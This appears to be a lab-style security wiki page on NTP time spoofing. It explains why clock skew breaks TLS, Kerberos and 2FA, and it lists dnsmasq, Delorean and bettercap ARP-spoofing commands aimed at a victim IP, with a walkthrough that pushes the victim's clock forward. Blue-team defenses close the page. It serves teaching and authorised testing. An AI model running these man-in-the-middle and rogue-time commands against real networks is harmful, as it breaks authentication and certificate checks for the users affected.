# NTP / Time Spoofing

Forging the time a host believes it is. As an on-path attacker or a rogue NTP
server you push a false clock — and because so much security is time-dependent,
moving the clock breaks or bypasses it.

**For learning and authorised testing only — systems you own or have written permission to test.**

Contents: how it works · why time matters · lab setup · tools · walkthrough ·
detection & defense.

---

## How it works

NTP (UDP 123) is unauthenticated by default. A client takes time from its
configured servers, from DHCP-supplied servers (option 42), or from whatever
answers on-path. Control the answer and you control the clock.

## Why moving the clock is dangerous

```text
TLS certificates   push forward -> "certificate expired"; push back -> a revoked/expired cert looks valid again
Kerberos           default skew tolerance ~5 min -> push outside it = auth DoS; manipulate to replay tickets
TOTP / 2FA         codes are time-windowed -> desync breaks or widens the window
Logs / SIEM        skew wrecks event correlation and forensic timelines
Time-based access  "business hours only" rules, scheduled jobs, cert/DNSSEC validity, caching
```

## Lab setup

```text
Attacker (Kali)  192.168.56.10   (MITM position + rogue time)
Victim           192.168.56.20
```

## Tools & positions

```bash
# Rogue NTP via rogue DHCP (hand yourself out as the time server) — see DHCP Spoofing
# dnsmasq:  dhcp-option=42,192.168.56.10

# Delorean — a malicious NTP server that answers with an attacker-chosen time
sudo python3 delorean.py -i eth0            # combine with a UDP/123 MITM to the victim

# Or MITM NTP and serve a skewed chrony/ntpd
sudo bettercap -iface eth0 -eval "set arp.spoof.targets 192.168.56.20; arp.spoof on"
```

---

## Walkthrough — jump a victim's clock to break TLS / Kerberos

**1. MITM the victim and run Delorean set well into the future:**

```bash
$ sudo python3 delorean.py -n -i eth0      # answers NTP with a date ~2 years ahead
Serving time: 2028-09-01 ... to 192.168.56.20
```

**2. Victim syncs and the clock jumps:**

```bash
victim$ date
Fri Sep  1 12:00:03 CEST 2028
```

**3. Downstream breakage:**

```text
victim$ curl https://intranet.lab
curl: (60) SSL certificate problem: certificate has expired   # cert valid-to is now "in the past"
# Kerberos: KRB_AP_ERR_SKEW (clock skew too great) -> logons to the domain fail
```

Forward = expire good certs / DoS auth. Backward = make an expired or revoked cert
look valid again (useful against a service that doesn't check revocation).

## Detection & defense (blue team)

```text
NTS (RFC 8915)   Network Time Security — authenticated NTP; the right long-term fix
Symmetric keys   authenticated NTP where NTS isn't available
Multiple uphosts diverse, trusted upstreams; reject an outlier
Step limits      chrony makestep/maxchange — refuse or cap a large sudden jump; log it
No NTP from DHCP  pin time servers on sensitive hosts; firewall UDP 123 to known servers only
Monitor          alert on large time steps, Kerberos SKEW errors, sudden cert-expiry spikes
```

> The MITM position → **ARP Spoofing**. Serving yourself as NTP via option 42 →
> **DHCP Spoofing**. Cert validity windows → **TLS / Certificate Spoofing**.
> Kerberos skew in AD → **Active Directory**.

---

<div align="center">

**Author / Gresa Hisa**

</div>
